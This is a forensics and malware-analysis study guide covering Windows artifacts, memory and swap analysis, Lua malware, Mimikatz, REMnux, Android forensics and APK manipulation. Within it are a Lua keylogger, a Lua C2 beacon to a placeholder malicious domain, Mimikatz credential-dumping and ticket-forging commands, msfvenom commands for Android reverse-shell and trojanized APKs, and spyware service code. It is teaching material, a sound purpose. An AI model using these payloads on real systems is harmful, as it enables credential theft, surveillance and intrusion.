Windows creates multiple types of artifacts that, when analyzed together, provide a complete picture of user activities. These artifacts complement each other and can reveal user behavior even when individual pieces of evidence are deleted or hidden.

### **📋 Event Logs**

**Location:** `C:\Windows\System32\winevt\Logs\`

**Primary Logs:**
- **Security.evtx:** Authentication, authorization, privilege usage
- **System.evtx:** System services, hardware, drivers
- **Application.evtx:** Application errors, warnings, information

**Forensic Analysis:**
```powershell
# Login analysis
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624} | 
    Select-Object TimeCreated, @{Name='User';Expression={$_.Properties[5].Value}}, 
    @{Name='LogonType';Expression={$_.Properties[8].Value}}

# Failed login attempts (potential brute force)
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} | 
    Group-Object @{Expression={$_.Properties[5].Value}} | 
    Sort-Object Count -Descending
```

### **📁 Prefetch Files (.pf)**

**Analysis Results Example:**
```
FIREFOX.EXE-A1B2C3D4.pf Analysis:
================================
Executable: C:\Program Files\Mozilla Firefox\firefox.exe
First Run: 2024-01-10 08:30:15
Last Run: 2024-01-15 16:45:22  
Run Count: 127 times
Files Accessed: 1,847 files
Directories: 156 directories
Volumes: C:\ (System), D:\ (Data), E:\ (USB-2024-01-15)

Forensic Insights:
- User regularly uses Firefox browser
- Accessed USB drive on January 15th
- Browser ran 127 times over 5-day period
- Accessed files from both system and data drives
```

### **🔗 Jump Lists**

**What are Jump Lists?**
Windows 7+ feature that provides quick access to recently used files and common tasks for applications.

**Locations:**
- **Automatic:** `%AppData%\Microsoft\Windows\Recent\AutomaticDestinations\`
- **Custom:** `%AppData%\Microsoft\Windows\Recent\CustomDestinations\`

**File Naming:** `[Application ID].automaticDestinations-ms`

**Forensic Information:**
- Recently opened files and folders
- Application usage patterns
- File access timestamps
- Network locations accessed

**Jump List Analysis Example:**
```
Microsoft Word Jump List Analysis:
=================================
Application: WINWORD.EXE (Microsoft Word)
Jump List File: 5d696d521de238c3.automaticDestinations-ms

Recent Files:
1. C:\Users\John\Documents\Financial_Report_2024.docx
   Last Access: 2024-01-15 14:30:25
   
2. \\SERVER01\Shared\Confidential\Merger_Plans.docx  
   Last Access: 2024-01-14 11:20:18
   
3. E:\USB_Drive\Backup\Personal_Notes.docx
   Last Access: 2024-01-13 09:45:33

Forensic Value:
- User accessed confidential merger documents
- Connected to company file server
- Used external USB drive for document storage
- Timeline shows recent document activity
```

### **🗂️ Shell Bags (Detailed)**

**Advanced ShellBag Analysis:**

Shell Bags provide evidence of folder interaction even when:
- Folders have been deleted
- Files have been removed
- External drives are disconnected
- Network shares are inaccessible

**Example Comprehensive Analysis:**
```
ShellBag Forensic Analysis - User: john.doe
===========================================

Folder Access Evidence:
1. C:\Users\john.doe\Desktop\Confidential_Project\
   First Access: 2024-01-08 13:20:15
   Last Access: 2024-01-15 17:30:42
   View Settings: Details view, sorted by modified date
   Status: Folder deleted 2024-01-16, but ShellBag remains

2. E:\USB_DRIVE_2024\Financial_Data\
   First Access: 2024-01-12 10:15:30
   Last Access: 2024-01-15 16:20:18
   Device: USB Mass Storage Device (Serial: 1234567890)
   Status: USB device not present, but access history preserved

3. \\FILESERVER01\Accounting\QuarterlyReports\
   First Access: 2024-01-10 08:45:12
   Last Access: 2024-01-14 15:30:25
   Network Path: Mapped drive Z:\
   Status: Network location accessed multiple times

4. C:\Users\john.doe\AppData\Local\Temp\extract_here_2024\
   First Access: 2024-01-13 14:22:08
   Last Access: 2024-01-13 14:25:33
   Status: Temporary extraction folder (deleted)

Timeline Reconstruction:
- Jan 8: Started working on confidential project
- Jan 10: Accessed network accounting files
- Jan 12: Connected USB drive, accessed financial data
- Jan 13: Extracted files to temp location (possibly suspicious archive)
- Jan 15: Final access to project and USB data
- Jan 16: Project folder deleted (potential evidence destruction)
```

### 📈 Timeline Analysis

**What is Timeline Analysis?**
- Chronological reconstruction of events
- Correlates multiple artifact sources
- Establishes sequence of user/system activities
- Critical for incident response

**Sources for Timeline:**
- File system timestamps (MAC times)
- Event logs
- Prefetch files
- Registry LastWrite times
- Browser history
- Network logs

**Tools:**
- Plaso/log2timeline
- Autopsy timeline feature
- X-Ways timeline

### 💾 RAM Dump Analysis

**Methods to capture RAM:**
1. **FTK Imager** – Live memory capture
2. **Magnet RAM Capture** – Free tool
3. **WinPmem** – Open-source dumper
4. **DumpIt** – Simple command-line tool

**Analysis with Volatility 3:**
```bash
# Basic commands
vol.py -f memory.dmp windows.info          # Image info
vol.py -f memory.dmp windows.pslist        # Running processes
vol.py -f memory.dmp windows.pstree        # Process tree
vol.py -f memory.dmp windows.netscan       # Network connections
vol.py -f memory.dmp windows.cmdline       # Command line arguments
```

### **💾 Linux Swap Memory**

**What is Swap Memory?**
Virtual memory extension that uses disk space when physical RAM is exhausted.

**Location Options:**
- **Swap Partition:** Dedicated disk partition (e.g., `/dev/sda2`)
- **Swap File:** Regular file used as swap space (e.g., `/swapfile`)

**Configuration Commands:**
```bash
# Check current swap usage
swapon --show
free -h

# Create swap file (1GB example)
sudo fallocate -l 1G /swapfile
sudo chmod 600 /swapfile
sudo mkswap /swapfile
sudo swapon /swapfile

# Make permanent in /etc/fstab
echo '/swapfile none swap sw 0 0' | sudo tee -a /etc/fstab
```

**🔍 Forensic Value of Swap:**

**Why Swap is Forensically Important:**
- **Sensitive Data Storage:** Passwords, encryption keys, private documents
- **Process Memory Dumps:** Complete memory contents of terminated processes  
- **Network Data:** Cached network communications and credentials
- **Deleted File Recovery:** File contents may persist in swap space
- **Malware Analysis:** Malware code and configuration data

**Swap Analysis Example:**
```bash
# Create forensic image of swap partition
sudo dd if=/dev/sda2 of=/evidence/swap_image.dd bs=4096 conv=noerror

# Search for specific strings in swap
strings /evidence/swap_image.dd | grep -i "password"
strings /evidence/swap_image.dd | grep -E "[0-9]{16}" | head -20  # Credit card numbers

# Extract potential files from swap
foremost -t all -i /evidence/swap_image.dd -o /evidence/swap_carved/

# Search for network artifacts
strings /evidence/swap_image.dd | grep -E "http[s]?://"
```

**Real-World Swap Forensics Case:**
```
Case: Corporate Data Theft Investigation
Swap File: /swapfile (4GB)
System: Ubuntu 20.04 LTS

Findings:
1. SSH private keys found in swap memory
   - RSA key for production server access
   - Key used 3 hours before investigation
   
2. Database credentials recovered
   - MySQL root password: "Tr0ub4dor&3"
   - Connection string to customer database
   
3. Encrypted file fragments
   - Partially decrypted ZIP archive contents
   - Customer personal information (PII)
   
4. Browser memory artifacts
   - Gmail authentication cookies
   - Corporate VPN connection logs
   
Timeline Correlation:
- Swap data correlates with prefetch files showing database tools
- Shell bags show access to "Customer_Data" folder (deleted)
- Event logs confirm VPN connection during suspicious timeframe
```

---

## 💻 System Internals & Memory Concepts

### 🔄 Processes, Threads, and Handlers

**Every task consists of multiple processes.**

**Components:**
* **Process** – Independent execution unit with its own memory space
* **Thread** – Lightweight execution unit within a process (shares process memory)
* **Handler** – Code that responds to events or exceptions

**Difference between Multi-tasking and Multi-processing:**
* **Multi-tasking** – Multiple tasks sharing single CPU (switches between them)
* **Multi-processing** – Multiple processes on multiple CPUs (true parallel processing)

### 💾 Memory Overflow Types

**What's the difference between Stack Overflow and Heap Overflow?**

**Stack Overflow:**
- Happens in stack memory (LIFO - Last In First Out)
- Caused by exceeding stack size (deep recursion, large local variables)
- Fixed, limited size (typically 1-8 MB)
- Fast allocation/deallocation

**Heap Overflow:**
- Happens in heap memory (dynamic allocation)
- Caused by buffer overflow in dynamically allocated memory
- Large, flexible size
- Slower allocation

**How this expression would process:**
```
(a+x)*c^d/e

Order of processing:
1. (a+x) - parentheses first
2. c^d - exponentiation
3. result * result - multiplication
4. result / e - division
```

### 🔧 CPU Registers in Malware Analysis

**What are Registers?**
Small, fast storage locations in the CPU used during program execution.

**Common Registers:**
* **EAX** – Accumulator (arithmetic, return values)
* **EBX** – Base register (pointer to data)
* **ECX** – Counter (loops)
* **EDX** – Data register (I/O operations)
* **ESI** – Source Index (memory operations)
* **EDI** – Destination Index (memory operations)
* **ESP** – Stack Pointer
* **EBP** – Base Pointer
* **EIP** – Instruction Pointer (next instruction)

**Tools:**
- Ghidra, IDA Pro (decompilers for static analysis)
- OllyDbg, x64dbg (debuggers for dynamic analysis)

---

## 🐍 Lua Programming Language

### **What is Lua?**

**Lua Overview:**
- **Name:** "Lua" means "moon" in Portuguese
- **Type:** Lightweight, embeddable scripting language
- **Created:** 1993 at Pontifical Catholic University of Rio de Janeiro, Brazil
- **Design Goals:** Simplicity, efficiency, portability, embeddability

**Technical Characteristics:**
- **Size:** Very small footprint (~150KB)
- **Performance:** Fast execution via register-based virtual machine
- **Memory:** Automatic garbage collection
- **Typing:** Dynamic typing with automatic coercion
- **Syntax:** Simple, clean syntax similar to Pascal/Python

### **Legitimate Uses of Lua:**

**Game Development:**
- **World of Warcraft:** Add-ons and user interface customization
- **Angry Birds:** Game logic scripting
- **Roblox:** User-generated content scripting
- **Wireshark:** Protocol dissector scripting

**Application Embedding:**
- **Adobe Lightroom:** Photo editing scripting
- **VLC Media Player:** Extension scripting
- **Nginx:** Web server configuration (OpenResty)
- **Redis:** Database scripting

**Compiler Concepts:**
- **Lex** – Lexical analyzer (tokenizer)
- **Yacc** – Parser generator (Yet Another Compiler Compiler)

**Example Legitimate Lua Script:**
```lua
-- Simple web server configuration (OpenResty/Nginx)
local http = require "resty.http"

function process_request()
    local httpc = http.new()
    local res, err = httpc:request_uri("http://api.example.com/data")
    
    if res and res.status == 200 then
        ngx.say("API Response: ", res.body)
    else
        ngx.log(ngx.ERR, "API request failed: ", err)
        ngx.status = 500
        ngx.say("Service temporarily unavailable")
    end
end

process_request()
```

### **🦠 Lua in Malware Development:**

**Why Attackers Choose Lua:**

**1. Low Detection Rates:**
- **Reason:** Less common than Python/PowerShell/JavaScript
- **Impact:** Fewer security products have Lua-specific detection
- **Example:** Antivirus engines may not have comprehensive Lua analysis

**2. Easy Embedding:**
- **Advantage:** Can be embedded in legitimate applications
- **Stealth:** Malicious code looks like legitimate scripting
- **Example:** Malicious World of Warcraft add-on containing keylogger

**3. Obfuscation Potential:**
- **Technique:** Dynamic code generation and execution
- **Example:** Loading malicious code from encrypted strings
- **Detection Difficulty:** Static analysis becomes much harder

**4. Cross-Platform Compatibility:**
- **Portability:** Same Lua code runs on Windows, Linux, macOS
- **Maintenance:** Single codebase for multiple targets
- **Distribution:** Easier to manage multi-platform campaigns

### **Malicious Lua Examples:**

**Simple Keylogger (Educational Purpose):**
```lua
-- WARNING: For educational analysis only
local ffi = require("ffi")
local C = ffi.C

-- Windows API declarations
ffi.cdef[[
int GetAsyncKeyState(int vKey);
void Sleep(int dwMilliseconds);
]]

-- Keylogging function
function capture_keys()
    local keys = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    local logfile = io.open("keylog.txt", "a")
    
    while true do
        for i = 1, #keys do
            local key = keys:byte(i)
            if C.GetAsyncKeyState(key) ~= 0 then
                logfile:write(keys:sub(i,i))
                logfile:flush()
            end
        end
        C.Sleep(10)  -- 10ms delay
    end
end

-- Start keylogging
capture_keys()
```

**Obfuscated Payload Loader:**
```lua
-- Heavily obfuscated malicious loader
local a,b,c = "load", "string", table.concat
local d = _G[a](_G[b].char(table.unpack({108,111,97,100,115,116,114,105,110,103})))
local e = {72,101,108,108,111,32,87,111,114,108,100}  -- "Hello World" in ASCII
local f = d(c(e):gsub(".", function(x) return string.char(x:byte() + 1) end))
-- Real malware would have encrypted payload here instead of "Hello World"
```

**Network Communication:**
```lua
-- Malicious C2 communication
local socket = require("socket")
local http = require("socket.http")
local json = require("json")

function beacon_home()
    local c2_server = "https://malicious-domain.com/api/checkin"
    local victim_id = get_victim_identifier()
    
    local payload = json.encode({
        id = victim_id,
        os = get_os_info(),
        user = get_current_user(),
        timestamp = os.time()
    })
    
    local response = http.request(c2_server, payload)
    
    if response then
        local commands = json.decode(response)
        execute_commands(commands)
    end
end

-- Beacon every 5 minutes
while true do
    beacon_home()
    socket.sleep(300)  -- 300 seconds = 5 minutes
end
```

### **🔍 Detecting Malicious Lua:**

**Static Analysis Indicators:**
- **Obfuscated Strings:** Excessive use of string.char(), table.concat()
- **Dynamic Loading:** load(), loadstring(), dofile() with encrypted data
- **System Calls:** FFI (Foreign Function Interface) usage for Windows/Linux APIs
- **Network Libraries:** socket, http, ssl modules for C2 communication
- **File Operations:** Unusual file access patterns, hidden file creation

**Dynamic Analysis Approach:**
```bash
# Monitor Lua process execution
strace -f -e trace=network,file lua malicious_script.lua

# Network traffic analysis
tcpdump -i eth0 -w lua_traffic.pcap host suspicious-domain.com

# File system monitoring
inotifywait -m -r /tmp /var/tmp --format '%T %w %f %e' --timefmt '%Y-%m-%d %H:%M:%S'
```

**Behavioral Indicators:**
- **Persistence:** Creating scheduled tasks, registry entries, startup scripts
- **Data Exfiltration:** Large outbound network transfers
- **Privilege Escalation:** Attempts to access system-level resources
- **Anti-Analysis:** VM detection, debugger evasion, time-based delays

**Forensic Lua Analysis Tools:**
- **Luadec:** Lua bytecode decompiler
- **IDA Pro:** Disassembler with Lua plugin support
- **Ghidra:** NSA reverse engineering framework
- **Custom Scripts:** Python/PowerShell for Lua artifact analysis

---

## 🔧 Advanced Attack Tools

### **🔑 Mimikatz**

**What is Mimikatz?**
Mimikatz is a post-exploitation tool that extracts plaintext passwords, hashes, PIN codes, and Kerberos tickets from memory. Created by Benjamin Delpy, it demonstrates serious Windows authentication weaknesses.

**Primary Capabilities:**

**1. Password Extraction:**
```cmd
# Basic password dumping
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Extract specific authentication data
sekurlsa::wdigest     # Windows Digest passwords
sekurlsa::kerberos    # Kerberos tickets
sekurlsa::msv         # NTLM hashes
sekurlsa::tspkg       # TsPkg passwords
```

**2. Pass-the-Hash Attacks:**
```cmd
# Use NTLM hash without cracking password
sekurlsa::pth /user:Administrator /domain:COMPANY /ntlm:aad3b435b51404eeaad3b435b51404ee /run:cmd.exe
```

**3. Golden Ticket Attacks:**
```cmd
# Create forged Kerberos tickets
kerberos::golden /user:FakeAdmin /domain:company.com /sid:S-1-5-21-1234567890-123456789-123456789 /krbtgt:aad3b435b51404eeaad3b435b51404ee /ticket:golden.kirbi
```

**4. Silver Ticket Attacks:**
```cmd
# Target specific services
kerberos::golden /user:FakeUser /domain:company.com /sid:S-1-5-21-1234567890-123456789-123456789 /target:server01.company.com /service:cifs /rc4:hash /ticket:silver.kirbi
```

**Mimikatz Usage Scenarios:**

**Legitimate Security Testing:**
- **Penetration Testing:** Assess Windows credential security
- **Red Team Exercises:** Simulate advanced persistent threats
- **Security Audits:** Identify credential exposure vulnerabilities
- **Incident Response Training:** Understand attacker techniques

**Malicious Usage:**
- **Lateral Movement:** Access other systems with stolen credentials
- **Persistence:** Maintain access through forged tickets
- **Privilege Escalation:** Obtain higher-level account access
- **Data Exfiltration:** Access sensitive resources with admin credentials

**Detection and Mitigation:**

**Detection Methods:**
```powershell
# PowerShell detection script
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4672} | 
    Where-Object {$_.Message -match "SeTcbPrivilege|SeDebugPrivilege"}

# Process monitoring
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4688} | 
    Where-Object {$_.Properties[5].Value -match "mimikatz|mimilib"}
```

**Mitigation Strategies:**
- **Credential Guard:** Windows Defender Credential Guard
- **LSA Protection:** Enable LSA (Local Security Authority) protection
- **Privilege Management:** Limit admin account usage
- **Network Segmentation:** Reduce lateral movement opportunities

### **🛠️ REMnux - The Ultimate Malware Analysis Toolkit**

**What is REMnux?**
REMnux is a Linux distribution specifically designed for reverse engineering and malware analysis. Created and maintained by Lenny Zeltser, it provides a comprehensive toolkit for security researchers.

**Key Features:**

**1. Pre-installed Analysis Tools:**
- **Static Analysis:** Ghidra, Radare2, objdump, strings, file
- **Dynamic Analysis:** Volatility, YARA, Wireshark, tcpdump
- **Network Analysis:** Burp Suite, mitmproxy, Netcat, Nmap
- **Document Analysis:** oledump, pdf-parser, peepdf, oletools

**2. Malware Sandboxing:**
- **Cuckoo Sandbox:** Automated malware analysis
- **CAPE Sandbox:** Configuration and payload extraction
- **Hybrid Analysis Integration:** Cloud-based analysis

**3. Memory Forensics:**
- **Volatility Framework:** RAM dump analysis
- **Rekall:** Advanced memory analysis
- **LiME:** Linux Memory Extractor

**REMnux Installation and Usage:**

**Installation Options:**
```bash
# Download REMnux VM (recommended)
wget https://remnux.org/get-remnux

# Install on existing Ubuntu
wget -O - https://remnux.org/get-remnux | sudo bash

# Docker container
docker pull remnux/remnux-distro:focal
```

**Common Analysis Workflows:**

**PDF Malware Analysis:**
```bash
# Analyze suspicious PDF
pdf-parser suspicious_document.pdf
peepdf suspicious_document.pdf
pdfid suspicious_document.pdf

# Extract embedded objects
pdf-parser -o 5 suspicious_document.pdf > extracted_object.bin
file extracted_object.bin
```

**Office Document Analysis:**
```bash
# Analyze malicious Word document
oledump.py malicious_document.docx
oleobj malicious_document.docx
oleid malicious_document.docx

# Extract VBA macros
olevba malicious_document.docx
```

**Network Traffic Analysis:**
```bash
# Analyze malware network communication
wireshark malware_traffic.pcap
tcpdump -r malware_traffic.pcap -nn
tshark -r malware_traffic.pcap -Y "dns or http"
```

**Memory Dump Analysis:**
```bash
# Volatility memory analysis
volatility -f memory_dump.raw imageinfo
volatility -f memory_dump.raw --profile=Win7SP1x64 pslist
volatility -f memory_dump.raw --profile=Win7SP1x64 netscan
volatility -f memory_dump.raw --profile=Win7SP1x64 malfind
```

**REMnux Specialized Tools:**

**JavaScript Deobfuscation:**
```bash
# SpiderMonkey JavaScript engine
js malicious_script.js

# Rhino JavaScript engine
rhino malicious_script.js

# Box-js (behavioral analysis)
box-js malicious_script.js
```

**Binary Analysis:**
```bash
# Ghidra project creation
analyzeHeadless /tmp/ghidra_project ProjectName -import malware.exe -scriptPath /opt/ghidra/scripts -postScript analyze_binary.py

# Radare2 analysis
r2 -A malware.exe
# Inside r2: aaa (analyze all), pdf (print disassembly function)
```

### 🌐 Internet-Scale Intelligence

**Shodan:**
- Search engine for Internet-connected devices
- Find exposed services, cameras, databases
- Security assessment
- 🔗 [[Shodan.io](https://www.shodan.io/)](https://www.shodan.io/)

**Use Cases:**
- Identify exposed assets
- IoT device discovery
- Vulnerability assessment
- Threat intelligence

---

## 📱 Mobile Forensics

### 🤖 Android Forensics

**Emulator vs Simulator:**
* **Emulator** – Replicates both hardware AND software (full device behavior)
* **Simulator** – Replicates software only (limited functionality)

### 📦 APK vs EXE Architecture

**APK (Android Package):**
- Actually a **ZIP file** (rename .apk → .zip to extract)
- Contains:
  - `classes.dex` – Dalvik Executable (bytecode)
  - AndroidManifest.xml
  - Resources (images, layouts)
  - Native libraries (.so files)
- Runs in **DVM (Dalvik Virtual Machine)** or ART runtime
- Platform-independent bytecode
- Memory addresses assigned at runtime

**EXE (Windows Executable):**
- **Compiled binary** (native machine code)
- Platform-specific (x86/x64)
- Direct memory addressing
- No virtual machine needed

**Key Difference:**
- APK = Packed/archived format
- EXE = Compiled format
- APK runs in VM, EXE runs directly on hardware

### 🛠️ Android Forensics Tools

**Primary Tools:**
1. **Andriller** – [[GitHub](https://github.com/den4uk/andriller)](https://github.com/den4uk/andriller)
   - Android data extraction
   - Password cracking
   - Decryption utilities

2. **Belkasoft Evidence Center**
   - Mobile and computer forensics
   - Belka GPT integration for analysis

3. **Magnet AXIOM**
   - Comprehensive mobile forensics
   - Cloud data acquisition

4. **Cellebrite UFED**
   - Industry standard
   - Physical and logical extraction
   - Bypass lock screens

5. **Oxygen Forensics**
   - OS forensic analysis
   - Cloud extraction

### 🔧 ADB (Android Debug Bridge)

**Installation:**
🔗 [[Install ADB Guide](https://www.xda-developers.com/install-adb-windows-macos-linux/)](https://www.xda-developers.com/install-adb-windows-macos-linux/)

**Essential ADB Commands:**
```bash
# Device Connection
adb devices                    # List connected devices
adb connect <ip>:<port>        # Wireless connection
adb disconnect                 # Disconnect device

# Wireless Setup
adb pair <ip>:<port>           # Pair device wirelessly
adb connect <ip>:<port>        # Connect after pairing

# File Operations
adb pull /sdcard/file.txt      # Copy from device
adb push file.txt /sdcard/     # Copy to device

# Backup/Restore
adb backup -all -f backup.ab   # Create full backup
adb restore backup.ab          # Restore backup

# Shell Access
adb shell                      # Interactive shell
adb shell ls /data/data/       # Execute single command

# Installation
adb install app.apk            # Install APK
adb uninstall com.package      # Uninstall app

# Logging
adb logcat                     # View device logs
adb logcat -c                  # Clear logs

# Device Info
adb shell getprop              # Device properties
adb shell dumpsys battery      # Battery info
```

### 🔓 Mobile Exploitation

**adbsploit:**
- Similar to Metasploit for Android
- Exploit framework for ADB-enabled devices
- Requires debugging enabled

**WakeLock Abuse:**
- Prevents device from sleeping
- Malware persistence technique
- Battery drain indicator

### 📱 Mobile Forensics Tasks

**Standard Investigation Tasks:**
1. Execute ADB commands on device (wired/wireless)
2. Create forensic image/backup of Android device
3. Exploit Android device using adbsploit (in controlled environment)
4. Analyze and backup device using Andriller

### 📚 Mobile Forensics Resources

**🔗 XDA Forums** – [[XDA Developers](https://www.xda-developers.com/)](https://www.xda-developers.com/)
- Best resource for mobile forensics
- Latest Android updates and exploits
- Community-driven knowledge base
- ADB cheatsheets and tutorials

### 🚁 Drone Forensics

**GEO Coordinates Extraction:**
- **Source:** `.dat` files from drone flight logs
- Contains GPS coordinates, altitude, timestamps
- Flight path reconstruction
- Pilot location identification

**Key Artifacts:**
- Flight logs
- SD card data
- Controller connection logs
- WiFi/Bluetooth pairing records

### 🔋 WakeLock Abuse

**What is WakeLock?**
WakeLock is an Android power management feature that allows applications to keep the device CPU, screen, or other components active even when the user is not actively using the device.

**Legitimate WakeLock Uses:**
- **Media Players:** Keep playing music when screen is off
- **Navigation Apps:** Maintain GPS and display during driving
- **Alarm Clocks:** Ensure alarms function when device sleeps
- **Video Calls:** Prevent screen timeout during calls

**Types of WakeLocks:**

**1. CPU WakeLock (PARTIAL_WAKE_LOCK):**
```java
PowerManager powerManager = (PowerManager) getSystemService(Context.POWER_SERVICE);
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "MyApp::MyWakeLockTag");
wakeLock.acquire();
// Keep CPU running
wakeLock.release();
```

**2. Screen WakeLock (SCREEN_DIM_WAKE_LOCK, SCREEN_BRIGHT_WAKE_LOCK):**
```java
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.SCREEN_BRIGHT_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP,
    "MyApp::ScreenWakeLock");
wakeLock.acquire();
// Keep screen on and bright
wakeLock.release();
```

### **🦠 Malicious WakeLock Abuse:**

**Attack Scenarios:**

**1. Battery Drain Attack:**
```java
// Malicious code that drains battery
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "Malware::BackgroundMining");
wakeLock.acquire();
// Never release - keeps CPU active for cryptocurrency mining
// No wakeLock.release() call = permanent battery drain
```

**2. Persistent Background Activity:**
```java
// Maintain network connections for C2 communication
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "SystemService::NetworkKeepAlive");
wakeLock.acquire();

while (true) {
    // Continuous communication with command & control server
    sendDataToC2Server();
    receiveCommandsFromC2();
    Thread.sleep(5000); // 5-second intervals
}
// Battery continuously drains for malicious communication
```

**3. Screen Overlay Attacks:**
```java
// Keep screen active for overlay attacks
PowerManager.WakeLock screenWakeLock = powerManager.newWakeLock(
    PowerManager.SCREEN_BRIGHT_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP,
    "SystemUI::OverlayService");
screenWakeLock.acquire();

// Display fake system dialogs over legitimate apps
showFakeSecurityDialog();
captureUserCredentials();
```

### **🔍 Detecting WakeLock Abuse:**

**Android Forensic Analysis:**

**1. Battery Usage Statistics:**
```bash
# ADB commands for battery analysis
adb shell dumpsys batterystats | grep -A 10 "Wake lock usage"
adb shell dumpsys batterystats | grep -A 5 "Top wake locks"

# Identify apps with excessive wake lock usage
adb shell dumpsys power | grep -A 20 "Wake Locks"
```

**2. Application Permission Analysis:**
```xml
<!-- AndroidManifest.xml - Check for wake lock permissions -->
<uses-permission android:name="android.permission.WAKE_LOCK" />
<uses-permission android:name="android.permission.DEVICE_POWER" />

<!-- Suspicious permission combinations -->
<uses-permission android:name="android.permission.INTERNET" />
<uses-permission android:name="android.permission.WAKE_LOCK" />
<uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />
```

**3. Runtime WakeLock Monitoring:**
```bash
# Monitor active wake locks
adb shell dumpsys power | grep -A 30 "PARTIAL_WAKE_LOCK"

# Battery historian analysis
python historian.py battery_dump.txt > battery_analysis.html
```

**Forensic Indicators of Abuse:**
- **Excessive Battery Drain:** Unusual power consumption patterns
- **Background Network Activity:** Continuous data usage when app not active
- **Thermal Issues:** Device heating due to constant CPU usage
- **Performance Degradation:** Slow device response due to resource exhaustion

### 📦 APK Manipulation

**What is APK Manipulation?**
The process of modifying Android Application Package (APK) files to inject malicious code, bypass security measures, or alter application behavior.

**Common Manipulation Techniques:**

**1. Using Msfvenom (Metasploit Framework):**
```bash
# Generate malicious Android payload
msfvenom -p android/meterpreter/reverse_tcp LHOST=attacker_ip LPORT=4444 -o malicious_payload.apk

# Generate payload as raw binary for injection
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f raw -o payload.bin

# Embed payload in existing APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -x legitimate_app.apk -o trojanized_app.apk
```

**2. Manual APK Modification Process:**
```bash
# Decompile APK using apktool
apktool d original_app.apk -o decompiled_app/

# Navigate to decompiled directory
cd decompiled_app/

# Modify AndroidManifest.xml to add malicious permissions
vim AndroidManifest.xml
# Add: <uses-permission android:name="android.permission.RECORD_AUDIO" />
#      <uses-permission android:name="android.permission.CAMERA" />

# Inject malicious code into existing activity
# Add malicious service to smali code
cp malicious_service.smali smali/com/original/app/

# Recompile modified APK
cd ..
apktool b decompiled_app/ -o modified_app.apk
```

**3. APK Signing with Jarsigner:**
```bash
# Generate keystore for signing
keytool -genkey -v -keystore my-release-key.keystore -alias alias_name -keyalg RSA -keysize 2048 -validity 10000

# Sign APK with jarsigner
jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore my-release-key.keystore modified_app.apk alias_name

# Verify APK signature
jarsigner -verify -verbose -certs modified_app.apk

# Align APK for optimization (optional)
zipalign -v 4 modified_app.apk aligned_modified_app.apk
```

**Advanced APK Manipulation:**

**Code Injection Example:**
```java
// Original legitimate activity
public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        
        // Injected malicious code
        startService(new Intent(this, MaliciousService.class));
    }
}

// Malicious service (added to APK)
public class MaliciousService extends Service {
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Background malicious activities
        new Thread(() -> {
            while (true) {
                sendLocationData();
                recordAudio();
                capturePhotos();
                try { Thread.sleep(60000); } catch (InterruptedException e) {}
            }
        }).start();
        
        return START_STICKY; // Restart if killed
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
```

### **🔍 APK Forensic Analysis:**

**Static Analysis Tools:**
```bash
# JADX - Java decompiler
jadx-gui suspicious_app.apk

# APK Analyzer (Android Studio)
# File > Profile or Debug APK > Select APK

# VirusTotal API analysis
curl -X POST 'https://www.virustotal.com/vtapi/v2/file/scan' \
     -F 'key=YOUR_API_KEY' \
     -F 'file=@suspicious_app.apk'
```

**Dynamic Analysis:**
```bash
# Install APK on emulator/device
adb install suspicious_app.apk

# Monitor system calls
adb shell strace -p $(adb shell pidof com.suspicious.app)

# Network traffic monitoring
adb shell tcpdump -i any -w /sdcard/traffic.pcap
adb pull /sdcard/traffic.pcap

# File system monitoring
adb shell inotifywait -m -r /sdcard /data/data/com.suspicious.app
```

**Indicators of Malicious Modification:**
- **Excessive Permissions:** Requesting unnecessary dangerous permissions
- **Code Obfuscation:** Heavily obfuscated or encrypted code sections
- **Network Communication:** Unexpected connections to external servers
- **File System Access:** Unusual file read/write patterns
- **Signature Mismatch:** Different signature than original developer

---

## 🌐 Network Forensics

### 📊 Traffic Analysis Tools

**tcpdump (Linux):**
```bash
tcpdump -i eth0                    # Capture on eth0
tcpdump -i eth0 -w capture.pcap    # Write to file
tcpdump -r capture.pcap            # Read from file
tcpdump -i eth0 port 80            # Filter by port
```

**NetworkMiner (Windows):**
- Passive network sniffer
- Extracts files from PCAP
- OS fingerprinting
- Credential extraction

**Wireshark:**
- GUI packet analyzer
- Deep protocol inspection
- Display filters for analysis

### 🔍 Wireshark Display Filters

**Categorized Cheatsheet:**

**Generally Used:**
```
ip.addr == 192.168.1.1         # Specific IP
tcp.port == 80                 # HTTP traffic
dns                            # DNS queries
http                           # HTTP traffic
tcp.stream eq 0                # Follow TCP stream
```

**Forensics-Specific:**
```
http.request                   # HTTP requests only
kerberos.CNameString           # Network authentication (Kerberos)
smb2                           # SMB file sharing
ftp-data                       # FTP data transfers
http.request.method == "POST"  # POST requests
http contains "password"       # Credential leakage
```

**Security Analysis:**
```
tcp.flags.syn==1 and tcp.flags.ack==0  # SYN scan detection
tcp.analysis.retransmission            # Network issues
icmp.type == 8                         # ICMP echo (ping)
arp                                    # ARP traffic (poisoning detection)
```

**Malware Traffic Analysis:**
Reference: [[malware-traffic-analysis.net](https://malware-traffic-analysis.net/)](https://malware-traffic-analysis.net)

### 🌐 HTTP Request Flow

**User Action → HTTP Request:**
1. User clicks link/button
2. HTTP request generated from client system
3. Request sent to server (can be filtered: `http.request`)
